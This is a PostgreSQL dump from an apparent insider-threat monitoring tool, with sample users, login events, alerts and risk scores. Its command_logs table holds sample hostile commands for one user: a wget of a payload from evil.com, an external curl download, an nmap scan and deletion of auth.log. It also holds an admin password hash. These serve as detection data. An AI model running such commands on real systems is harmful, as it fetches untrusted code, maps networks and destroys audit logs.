--
-- PostgreSQL database dump
--

\restrict z6TAUfdakRsaeZ9o3DlT6GL28PTc1mDEeZEqWj4vn0nKr4gmde9AYgJH5v2cDKy

-- Dumped from database version 15.17
-- Dumped by pg_dump version 15.17

SET statement_timeout = 0;
SET lock_timeout = 0;
SET idle_in_transaction_session_timeout = 0;
SET client_encoding = 'UTF8';
SET standard_conforming_strings = on;
SELECT pg_catalog.set_config('search_path', '', false);
SET check_function_bodies = false;
SET xmloption = content;
SET client_min_messages = warning;
SET row_security = off;

SET default_tablespace = '';

SET default_table_access_method = heap;

--
-- Name: alerts; Type: TABLE; Schema: public; Owner: -
--

CREATE TABLE public.alerts (
    id integer NOT NULL,
    monitored_user_id integer NOT NULL,
    alert_type character varying(100),
    severity character varying(20),
    status character varying(20),
    anomaly_score double precision,
    "timestamp" timestamp without time zone,
    description text
);


--
-- Name: alerts_id_seq; Type: SEQUENCE; Schema: public; Owner: -
--

CREATE SEQUENCE public.alerts_id_seq
    AS integer
    START WITH 1
    INCREMENT BY 1
    NO MINVALUE
    NO MAXVALUE
    CACHE 1;


--
-- Name: alerts_id_seq; Type: SEQUENCE OWNED BY; Schema: public; Owner: -
--

ALTER SEQUENCE public.alerts_id_seq OWNED BY public.alerts.id;


--
-- Name: auth_logs; Type: TABLE; Schema: public; Owner: -
--

CREATE TABLE public.auth_logs (
    id integer NOT NULL,
    monitored_user_id integer NOT NULL,
    event_id character varying(64),
    event_type character varying(50),
    "timestamp" timestamp without time zone NOT NULL,
    source_ip character varying(45),
    success boolean
);


--
-- Name: auth_logs_id_seq; Type: SEQUENCE; Schema: public; Owner: -
--

CREATE SEQUENCE public.auth_logs_id_seq
    AS integer
    START WITH 1
    INCREMENT BY 1
    NO MINVALUE
    NO MAXVALUE
    CACHE 1;


--
-- Name: auth_logs_id_seq; Type: SEQUENCE OWNED BY; Schema: public; Owner: -
--

ALTER SEQUENCE public.auth_logs_id_seq OWNED BY public.auth_logs.id;


--
-- Name: command_logs; Type: TABLE; Schema: public; Owner: -
--

CREATE TABLE public.command_logs (
    id integer NOT NULL,
    monitored_user_id integer NOT NULL,
    event_id character varying(64),
    command text,
    "timestamp" timestamp without time zone NOT NULL,
    hostname character varying(100),
    is_suspicious boolean
);


--
-- Name: command_logs_id_seq; Type: SEQUENCE; Schema: public; Owner: -
--

CREATE SEQUENCE public.command_logs_id_seq
    AS integer
    START WITH 1
    INCREMENT BY 1
    NO MINVALUE
    NO MAXVALUE
    CACHE 1;


--
-- Name: command_logs_id_seq; Type: SEQUENCE OWNED BY; Schema: public; Owner: -
--

ALTER SEQUENCE public.command_logs_id_seq OWNED BY public.command_logs.id;


--
-- Name: file_logs; Type: TABLE; Schema: public; Owner: -
--

CREATE TABLE public.file_logs (
    id integer NOT NULL,
    monitored_user_id integer NOT NULL,
    event_id character varying(64),
    filename character varying(500),
    action character varying(50),
    "timestamp" timestamp without time zone NOT NULL,
    is_sensitive boolean
);


--
-- Name: file_logs_id_seq; Type: SEQUENCE; Schema: public; Owner: -
--

CREATE SEQUENCE public.file_logs_id_seq
    AS integer
    START WITH 1
    INCREMENT BY 1
    NO MINVALUE
    NO MAXVALUE
    CACHE 1;


--
-- Name: file_logs_id_seq; Type: SEQUENCE OWNED BY; Schema: public; Owner: -
--

ALTER SEQUENCE public.file_logs_id_seq OWNED BY public.file_logs.id;


--
-- Name: monitored_users; Type: TABLE; Schema: public; Owner: -
--

CREATE TABLE public.monitored_users (
    id integer NOT NULL,
    username character varying(100) NOT NULL,
    email character varying(120),
    department character varying(100),
    risk_score double precision,
    last_seen timestamp without time zone
);


--
-- Name: monitored_users_id_seq; Type: SEQUENCE; Schema: public; Owner: -
--

CREATE SEQUENCE public.monitored_users_id_seq
    AS integer
    START WITH 1
    INCREMENT BY 1
    NO MINVALUE
    NO MAXVALUE
    CACHE 1;


--
-- Name: monitored_users_id_seq; Type: SEQUENCE OWNED BY; Schema: public; Owner: -
--

ALTER SEQUENCE public.monitored_users_id_seq OWNED BY public.monitored_users.id;


--
-- Name: risk_scores; Type: TABLE; Schema: public; Owner: -
--

CREATE TABLE public.risk_scores (
    id integer NOT NULL,
    monitored_user_id integer NOT NULL,
    date date NOT NULL,
    score double precision NOT NULL
);


--
-- Name: risk_scores_id_seq; Type: SEQUENCE; Schema: public; Owner: -
--

CREATE SEQUENCE public.risk_scores_id_seq
    AS integer
    START WITH 1
    INCREMENT BY 1
    NO MINVALUE
    NO MAXVALUE
    CACHE 1;


--
-- Name: risk_scores_id_seq; Type: SEQUENCE OWNED BY; Schema: public; Owner: -
--

ALTER SEQUENCE public.risk_scores_id_seq OWNED BY public.risk_scores.id;


--
-- Name: users; Type: TABLE; Schema: public; Owner: -
--

CREATE TABLE public.users (
    id integer NOT NULL,
    email character varying(120) NOT NULL,
    password_hash character varying(256) NOT NULL,
    role character varying(20),
    created_at timestamp without time zone
);


--
-- Name: users_id_seq; Type: SEQUENCE; Schema: public; Owner: -
--

CREATE SEQUENCE public.users_id_seq
    AS integer
    START WITH 1
    INCREMENT BY 1
    NO MINVALUE
    NO MAXVALUE
    CACHE 1;


--
-- Name: users_id_seq; Type: SEQUENCE OWNED BY; Schema: public; Owner: -
--

ALTER SEQUENCE public.users_id_seq OWNED BY public.users.id;


--
-- Name: alerts id; Type: DEFAULT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.alerts ALTER COLUMN id SET DEFAULT nextval('public.alerts_id_seq'::regclass);


--
-- Name: auth_logs id; Type: DEFAULT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.auth_logs ALTER COLUMN id SET DEFAULT nextval('public.auth_logs_id_seq'::regclass);


--
-- Name: command_logs id; Type: DEFAULT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.command_logs ALTER COLUMN id SET DEFAULT nextval('public.command_logs_id_seq'::regclass);


--
-- Name: file_logs id; Type: DEFAULT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.file_logs ALTER COLUMN id SET DEFAULT nextval('public.file_logs_id_seq'::regclass);


--
-- Name: monitored_users id; Type: DEFAULT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.monitored_users ALTER COLUMN id SET DEFAULT nextval('public.monitored_users_id_seq'::regclass);


--
-- Name: risk_scores id; Type: DEFAULT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.risk_scores ALTER COLUMN id SET DEFAULT nextval('public.risk_scores_id_seq'::regclass);


--
-- Name: users id; Type: DEFAULT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.users ALTER COLUMN id SET DEFAULT nextval('public.users_id_seq'::regclass);


--
-- Data for Name: alerts; Type: TABLE DATA; Schema: public; Owner: -
--

COPY public.alerts (id, monitored_user_id, alert_type, severity, status, anomaly_score, "timestamp", description) FROM stdin;
1	3	Brute Force / Auth Anomaly	Medium	Open	40	2026-03-25 03:30:09.298398	Anomaly score 40.0/100. Failed logins: 9, Sensitive files: 0, Suspicious cmds: 0, Off-hours logins: 13.
2	5	Behavioral Anomaly	Medium	Open	56.3	2026-03-25 03:30:09.302428	Anomaly score 56.3/100. Failed logins: 0, Sensitive files: 0, Suspicious cmds: 0, Off-hours logins: 0.
3	7	Behavioral Anomaly	Medium	Open	56.3	2026-03-25 03:30:09.305534	Anomaly score 56.3/100. Failed logins: 0, Sensitive files: 0, Suspicious cmds: 0, Off-hours logins: 0.
8	5	Behavioral Anomaly	High	Open	60	2026-03-30 20:24:50.527069	Anomaly score 62.3/100. Failed logins: 0, Sensitive files: 0, Suspicious cmds: 0, Off-hours logins: 0.
10	7	Behavioral Anomaly	High	Open	60	2026-03-30 20:24:50.529444	Anomaly score 62.3/100. Failed logins: 0, Sensitive files: 0, Suspicious cmds: 0, Off-hours logins: 0.
7	3	Brute Force / Auth Anomaly	Critical	Open	81.1	2026-03-30 20:24:50.525858	Anomaly score 100.0/100. Failed logins: 9, Sensitive files: 0, Suspicious cmds: 0, Off-hours logins: 13.
4	1	Behavioral Anomaly	High	Open	64.6	2026-03-30 20:24:50.520869	Anomaly score 79.8/100. Failed logins: 0, Sensitive files: 0, Suspicious cmds: 0, Off-hours logins: 0.
5	2	Suspicious Command Execution	Critical	Open	100	2026-03-30 20:24:50.5233	Anomaly score 60.0/100. Failed logins: 0, Sensitive files: 0, Suspicious cmds: 0, Off-hours logins: 0.
6	4	Behavioral Anomaly	High	Open	61.5	2026-03-30 20:24:50.524633	Anomaly score 60.0/100. Failed logins: 0, Sensitive files: 0, Suspicious cmds: 0, Off-hours logins: 0.
9	6	Off-Hours Activity	High	Open	74	2026-03-30 20:24:50.52827	Anomaly score 93.0/100. Failed logins: 2, Sensitive files: 0, Suspicious cmds: 0, Off-hours logins: 10.
11	5	Behavioral Anomaly	High	Open	60	2026-04-04 03:45:27.593505	Anomaly score 60.0/100. Failed logins: 0, Sensitive files: 0, Suspicious cmds: 0, Off-hours logins: 0.
12	7	Behavioral Anomaly	High	Open	60	2026-04-04 03:45:27.599374	Anomaly score 60.0/100. Failed logins: 0, Sensitive files: 0, Suspicious cmds: 0, Off-hours logins: 0.
13	2	Suspicious Command Execution	Critical	Open	100	2026-04-04 03:45:27.602694	Anomaly score 100.0/100. Failed logins: 5, Sensitive files: 5, Suspicious cmds: 5, Off-hours logins: 7.
14	3	Brute Force / Auth Anomaly	Critical	Open	81.1	2026-04-04 03:45:27.605287	Anomaly score 81.1/100. Failed logins: 9, Sensitive files: 0, Suspicious cmds: 0, Off-hours logins: 13.
15	1	Behavioral Anomaly	High	Open	64.6	2026-04-04 03:45:27.607635	Anomaly score 64.6/100. Failed logins: 0, Sensitive files: 0, Suspicious cmds: 0, Off-hours logins: 0.
16	4	Behavioral Anomaly	High	Open	61.5	2026-04-04 03:45:27.610583	Anomaly score 61.5/100. Failed logins: 0, Sensitive files: 0, Suspicious cmds: 0, Off-hours logins: 0.
17	6	Off-Hours Activity	High	Open	74	2026-04-04 03:45:27.61263	Anomaly score 74.0/100. Failed logins: 2, Sensitive files: 0, Suspicious cmds: 0, Off-hours logins: 10.
\.


--
-- Data for Name: auth_logs; Type: TABLE DATA; Schema: public; Owner: -
--

COPY public.auth_logs (id, monitored_user_id, event_id, event_type, "timestamp", source_ip, success) FROM stdin;
1	1	60cb8181b395b63d837eb4ee10c847f1	login	2024-01-15 08:32:10	192.168.1.10	t
2	1	033c8d63fd3a9d4d4802396bf7642b25	logout	2024-01-15 17:45:00	192.168.1.10	t
3	1	979fc0bbc6f2b6ccefcc669dfc629d4c	login	2024-01-16 08:55:20	192.168.1.10	t
4	1	0f23227d54779fe6a0cbd769feff737f	logout	2024-01-16 18:02:00	192.168.1.10	t
5	1	9d013cd771f057ae7e2692546af97a8c	login	2024-01-17 09:10:05	192.168.1.10	t
6	1	a4a57184cf14062c044442640e354e34	logout	2024-01-17 17:50:00	192.168.1.10	t
7	2	4c641ed9d495a5917f8deb683cc277fc	login	2024-01-15 09:01:00	192.168.1.20	t
8	2	c9f5c9b55dd930e8300fc97a467a6e93	logout	2024-01-15 17:30:00	192.168.1.20	t
9	2	a5f0e34ce0b567f2a1a7e56faa7a424e	login	2024-01-16 09:15:00	192.168.1.20	t
10	2	2a8c96bf5a88cce129a528952c87e355	logout	2024-01-16 18:00:00	192.168.1.20	t
11	2	b70597a55c9a461e2635ea7b9f4e33de	login	2024-01-17 08:45:00	192.168.1.20	t
12	2	96595dd528a3933bff98f52b800cf5da	logout	2024-01-17 17:55:00	192.168.1.20	t
13	3	94ec1d4ed7a6740b2a4f233d0fa06f3b	login	2024-01-15 02:14:33	10.0.0.55	f
14	3	4a8bb951906e086cebb11e932194c7ac	login	2024-01-15 02:14:45	10.0.0.55	f
15	3	6b58e3d11a61c0c9cf23a68652425371	login	2024-01-15 02:14:58	10.0.0.55	f
16	3	2c8fc2fbf21ce2e5d2bc62ed2ef0011e	login	2024-01-15 02:15:10	10.0.0.55	f
17	3	f056da28ad8668071ebe7d0a57f7f398	login	2024-01-15 02:15:22	10.0.0.55	f
18	3	72c6b575e54391ca09e66aa365f261b9	login	2024-01-15 02:15:40	10.0.0.55	f
19	3	2ecfb30b810d2c630e7ab104ad4c976a	login	2024-01-15 02:16:01	10.0.0.55	f
20	3	d9e8ef80cb4aa5388fecab28983f191a	login	2024-01-15 02:16:15	10.0.0.55	f
21	3	7a7ac5909313965356bad7b6470144f3	login	2024-01-15 02:16:30	10.0.0.55	f
22	3	553ae272d3833136e4a4426bd961db31	login	2024-01-15 02:16:44	10.0.0.55	t
23	3	a166e095ac12b221b0d46b9a6a7c5eee	logout	2024-01-15 03:00:00	10.0.0.55	t
24	3	4ba9b240b9b2795b614f6a94ad5698b7	login	2024-01-16 23:45:11	172.16.0.99	t
25	3	c23d3c979481b2998c7b4eeca733f961	logout	2024-01-17 00:30:00	172.16.0.99	t
26	4	3f4be5dc83e433691abecc0743743921	login	2024-01-15 08:20:00	192.168.1.30	t
27	4	e60ecc80df8f5dd3725eb9de6a72bd27	logout	2024-01-15 17:40:00	192.168.1.30	t
28	4	e2f4f8159214a29c1c38ccfc2c176198	login	2024-01-16 08:35:00	192.168.1.30	t
29	4	a2a27221b6bc919245df60bad9854b2f	logout	2024-01-16 17:55:00	192.168.1.30	t
30	4	a8724c83860122a8dbe206d103fc9677	login	2024-01-17 08:50:00	192.168.1.30	t
31	4	19a10255335ff486ac3fcd34db6af176	logout	2024-01-17 18:10:00	192.168.1.30	t
32	5	a97125f727a8f6cbcb1dfdc8901a9c57	login	2024-01-15 09:20:00	192.168.1.40	t
33	5	db64a410a5b8418f16a53232a6add8ee	logout	2024-01-15 17:25:00	192.168.1.40	t
34	5	9b1e08029e2dc87777cedec56e18fade	login	2024-01-16 09:05:00	192.168.1.40	t
35	5	fd9f39f771be77ac44cad12cb4c09a83	logout	2024-01-16 17:45:00	192.168.1.40	t
36	6	2a71e26369dc8f8508839e27f89cb750	login	2024-01-15 22:10:00	10.0.0.11	t
37	6	617902d0f0a87f73658fdf6f792de374	logout	2024-01-15 23:05:00	10.0.0.11	t
38	6	bd7f417fa64e2882c4bb74b9d581d525	login	2024-01-16 01:15:00	10.0.0.22	t
39	6	c55e5262f97b14a5a088a24b2fbf676c	logout	2024-01-16 01:20:00	10.0.0.22	t
40	6	c787a3f5594db30c662114f431fc8365	login	2024-01-16 01:22:00	172.16.5.50	t
41	6	7239db34c07d2325756bd3003791c39e	logout	2024-01-16 03:40:00	172.16.5.50	t
42	6	495b4cfa457003b3807348e65e35c60c	login	2024-01-16 23:55:00	10.0.0.88	t
43	6	bee624f5f2ba2e14c74008b4361edf24	login	2024-01-17 00:10:00	192.168.9.99	f
44	6	98b9e3600e398a9097b459766b70ba3f	login	2024-01-17 00:11:00	10.0.0.77	f
45	6	83ef2cab02f7a77773ca14de882920ea	logout	2024-01-17 02:30:00	10.0.0.88	t
46	7	1b7dd6884f896cbea2d26d26776e4c2f	login	2024-01-15 08:40:00	192.168.1.50	t
47	7	8311d0a2bc8a89e981f181bcc319566d	logout	2024-01-15 17:35:00	192.168.1.50	t
48	7	4ae65b2f34164cddfbbb52427a395f3f	login	2024-01-16 08:55:00	192.168.1.50	t
49	7	4374ce8f505205751d526ac603f6819f	logout	2024-01-16 17:50:00	192.168.1.50	t
50	1	2030139cb13d7508fa1a077c9ae701cc	login	2024-01-10 09:15:00	10.0.0.1	t
51	1	0ae5398078d1cdc9fc94570e30b95775	login	2024-01-11 08:50:00	10.0.0.1	t
52	1	e46403f7d2d7e79cb80bb8b6f4b26f41	login	2024-01-12 09:05:00	10.0.0.1	t
53	1	418700d4d2599a4694eeb8d21536644a	login	2024-01-13 09:20:00	10.0.0.1	t
54	1	1aef1718966a4290d11955ca5c0013f5	login	2024-01-14 08:45:00	10.0.0.1	t
55	2	26768ddf75c29ffb9827c2022ef71437	login	2024-01-10 02:15:00	192.168.1.10	f
56	2	8ab16459ef7096b9cdfe16da7f96236c	login	2024-01-10 02:17:00	192.168.1.11	f
57	2	265106060a0156344091677bc9abd2a6	login	2024-01-10 02:19:00	192.168.1.12	f
58	2	8452a81236bbe33ce67c565017431a4e	login	2024-01-10 02:21:00	192.168.1.13	t
59	2	f1492bc5adbc892de4d33362432b406f	login	2024-01-11 23:45:00	10.5.5.5	f
60	2	1ab9175c25a53f25786b1213d5898b4f	login	2024-01-11 23:47:00	10.5.5.6	f
61	2	eab086061956afeec76e024441a332bf	login	2024-01-12 01:30:00	172.16.0.1	t
\.


--
-- Data for Name: command_logs; Type: TABLE DATA; Schema: public; Owner: -
--

COPY public.command_logs (id, monitored_user_id, event_id, command, "timestamp", hostname, is_suspicious) FROM stdin;
1	2	b6a17bd95c6ab1ceca4f39aaca4d2330	wget http://evil.com/payload.sh	2024-01-10 02:28:00	BOB-PC	t
2	2	006b87c5ce21e2f984bd51a4373c7127	curl -o /tmp/x http://external.com/file	2024-01-10 02:29:00	BOB-PC	t
3	2	fbd01fd0ece7b63afcd5fb906da29db7	base64 -d secret.txt > out.bin	2024-01-10 02:30:00	BOB-PC	t
4	2	d04872ae7e1b6f06e9d64dc0af13ba8b	nmap -sV 192.168.1.0/24	2024-01-11 23:51:00	BOB-PC	t
5	2	704bf5bde562bfa26371540c92a42b6c	rm -rf /var/log/auth.log	2024-01-12 01:36:00	BOB-PC	t
\.


--
-- Data for Name: file_logs; Type: TABLE DATA; Schema: public; Owner: -
--

COPY public.file_logs (id, monitored_user_id, event_id, filename, action, "timestamp", is_sensitive) FROM stdin;
1	2	3b5f146b5c4e7b3bbe4ffee347af9ac9	salary_2024.xlsx	read	2024-01-10 02:25:00	t
2	2	689fbf2e8c7b7169dd94c6e532af9a28	credential_store.txt	read	2024-01-10 02:26:00	t
3	2	ccbdee740a41ccbbd7d6ba07093b7591	financial_report_q4.pdf	read	2024-01-10 02:27:00	t
4	2	946431309ed654d72565f7d41cb11b0c	password_list.txt	read	2024-01-11 23:50:00	t
5	2	009d4f48bb9598b4046c1fff91acfc58	confidential_project.docx	read	2024-01-12 01:35:00	t
\.


--
-- Data for Name: monitored_users; Type: TABLE DATA; Schema: public; Owner: -
--

COPY public.monitored_users (id, username, email, department, risk_score, last_seen) FROM stdin;
5	eve	eve@company.com	Marketing	60	2024-01-16 17:45:00
7	grace	grace@company.com	Engineering	60	2024-01-16 17:50:00
2	bob	bob@company.com	Finance	100	2024-01-17 17:55:00
3	charlie	charlie@company.com	IT	81.1	2024-01-17 00:30:00
1	alice	alice@company.com	Engineering	64.6	2024-01-17 17:50:00
4	diana	diana@company.com	HR	61.5	2024-01-17 18:10:00
6	frank	frank@company.com	IT	74	2024-01-17 02:30:00
\.


--
-- Data for Name: risk_scores; Type: TABLE DATA; Schema: public; Owner: -
--

COPY public.risk_scores (id, monitored_user_id, date, score) FROM stdin;
1	1	2026-03-25	0
2	2	2026-03-25	0
3	3	2026-03-25	40
4	4	2026-03-25	0
5	5	2026-03-25	56.3
6	6	2026-03-25	33.3
7	7	2026-03-25	56.3
12	5	2026-03-30	60
14	7	2026-03-30	60
9	2	2026-03-30	100
11	3	2026-03-30	81.1
8	1	2026-03-30	64.6
10	4	2026-03-30	61.5
13	6	2026-03-30	74
15	5	2026-04-04	60
16	7	2026-04-04	60
17	2	2026-04-04	100
18	3	2026-04-04	81.1
19	1	2026-04-04	64.6
20	4	2026-04-04	61.5
21	6	2026-04-04	74
\.


--
-- Data for Name: users; Type: TABLE DATA; Schema: public; Owner: -
--

COPY public.users (id, email, password_hash, role, created_at) FROM stdin;
1	admin@company.com	scrypt:32768:8:1$qXpvZ5D8Cy0RXKmv$4a465e23ce5d68d4f5b49274965c218e5577790f0a315584df9cc53930538f25d7032cb3a9a068b506eebbd127ffe441f326fa66960501a09dc6f7b45ac9f947	admin	2026-03-25 03:28:09.426641
\.


--
-- Name: alerts_id_seq; Type: SEQUENCE SET; Schema: public; Owner: -
--

SELECT pg_catalog.setval('public.alerts_id_seq', 17, true);


--
-- Name: auth_logs_id_seq; Type: SEQUENCE SET; Schema: public; Owner: -
--

SELECT pg_catalog.setval('public.auth_logs_id_seq', 61, true);


--
-- Name: command_logs_id_seq; Type: SEQUENCE SET; Schema: public; Owner: -
--

SELECT pg_catalog.setval('public.command_logs_id_seq', 5, true);


--
-- Name: file_logs_id_seq; Type: SEQUENCE SET; Schema: public; Owner: -
--

SELECT pg_catalog.setval('public.file_logs_id_seq', 5, true);


--
-- Name: monitored_users_id_seq; Type: SEQUENCE SET; Schema: public; Owner: -
--

SELECT pg_catalog.setval('public.monitored_users_id_seq', 7, true);


--
-- Name: risk_scores_id_seq; Type: SEQUENCE SET; Schema: public; Owner: -
--

SELECT pg_catalog.setval('public.risk_scores_id_seq', 21, true);


--
-- Name: users_id_seq; Type: SEQUENCE SET; Schema: public; Owner: -
--

SELECT pg_catalog.setval('public.users_id_seq', 1, true);


--
-- Name: alerts alerts_pkey; Type: CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.alerts
    ADD CONSTRAINT alerts_pkey PRIMARY KEY (id);


--
-- Name: auth_logs auth_logs_event_id_key; Type: CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.auth_logs
    ADD CONSTRAINT auth_logs_event_id_key UNIQUE (event_id);


--
-- Name: auth_logs auth_logs_pkey; Type: CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.auth_logs
    ADD CONSTRAINT auth_logs_pkey PRIMARY KEY (id);


--
-- Name: command_logs command_logs_event_id_key; Type: CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.command_logs
    ADD CONSTRAINT command_logs_event_id_key UNIQUE (event_id);


--
-- Name: command_logs command_logs_pkey; Type: CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.command_logs
    ADD CONSTRAINT command_logs_pkey PRIMARY KEY (id);


--
-- Name: file_logs file_logs_event_id_key; Type: CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.file_logs
    ADD CONSTRAINT file_logs_event_id_key UNIQUE (event_id);


--
-- Name: file_logs file_logs_pkey; Type: CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.file_logs
    ADD CONSTRAINT file_logs_pkey PRIMARY KEY (id);


--
-- Name: monitored_users monitored_users_pkey; Type: CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.monitored_users
    ADD CONSTRAINT monitored_users_pkey PRIMARY KEY (id);


--
-- Name: monitored_users monitored_users_username_key; Type: CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.monitored_users
    ADD CONSTRAINT monitored_users_username_key UNIQUE (username);


--
-- Name: risk_scores risk_scores_monitored_user_id_date_key; Type: CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.risk_scores
    ADD CONSTRAINT risk_scores_monitored_user_id_date_key UNIQUE (monitored_user_id, date);


--
-- Name: risk_scores risk_scores_pkey; Type: CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.risk_scores
    ADD CONSTRAINT risk_scores_pkey PRIMARY KEY (id);


--
-- Name: users users_email_key; Type: CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.users
    ADD CONSTRAINT users_email_key UNIQUE (email);


--
-- Name: users users_pkey; Type: CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.users
    ADD CONSTRAINT users_pkey PRIMARY KEY (id);


--
-- Name: alerts alerts_monitored_user_id_fkey; Type: FK CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.alerts
    ADD CONSTRAINT alerts_monitored_user_id_fkey FOREIGN KEY (monitored_user_id) REFERENCES public.monitored_users(id);


--
-- Name: auth_logs auth_logs_monitored_user_id_fkey; Type: FK CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.auth_logs
    ADD CONSTRAINT auth_logs_monitored_user_id_fkey FOREIGN KEY (monitored_user_id) REFERENCES public.monitored_users(id);


--
-- Name: command_logs command_logs_monitored_user_id_fkey; Type: FK CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.command_logs
    ADD CONSTRAINT command_logs_monitored_user_id_fkey FOREIGN KEY (monitored_user_id) REFERENCES public.monitored_users(id);


--
-- Name: file_logs file_logs_monitored_user_id_fkey; Type: FK CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.file_logs
    ADD CONSTRAINT file_logs_monitored_user_id_fkey FOREIGN KEY (monitored_user_id) REFERENCES public.monitored_users(id);


--
-- Name: risk_scores risk_scores_monitored_user_id_fkey; Type: FK CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.risk_scores
    ADD CONSTRAINT risk_scores_monitored_user_id_fkey FOREIGN KEY (monitored_user_id) REFERENCES public.monitored_users(id);


--
-- PostgreSQL database dump complete
--

\unrestrict z6TAUfdakRsaeZ9o3DlT6GL28PTc1mDEeZEqWj4vn0nKr4gmde9AYgJH5v2cDKy

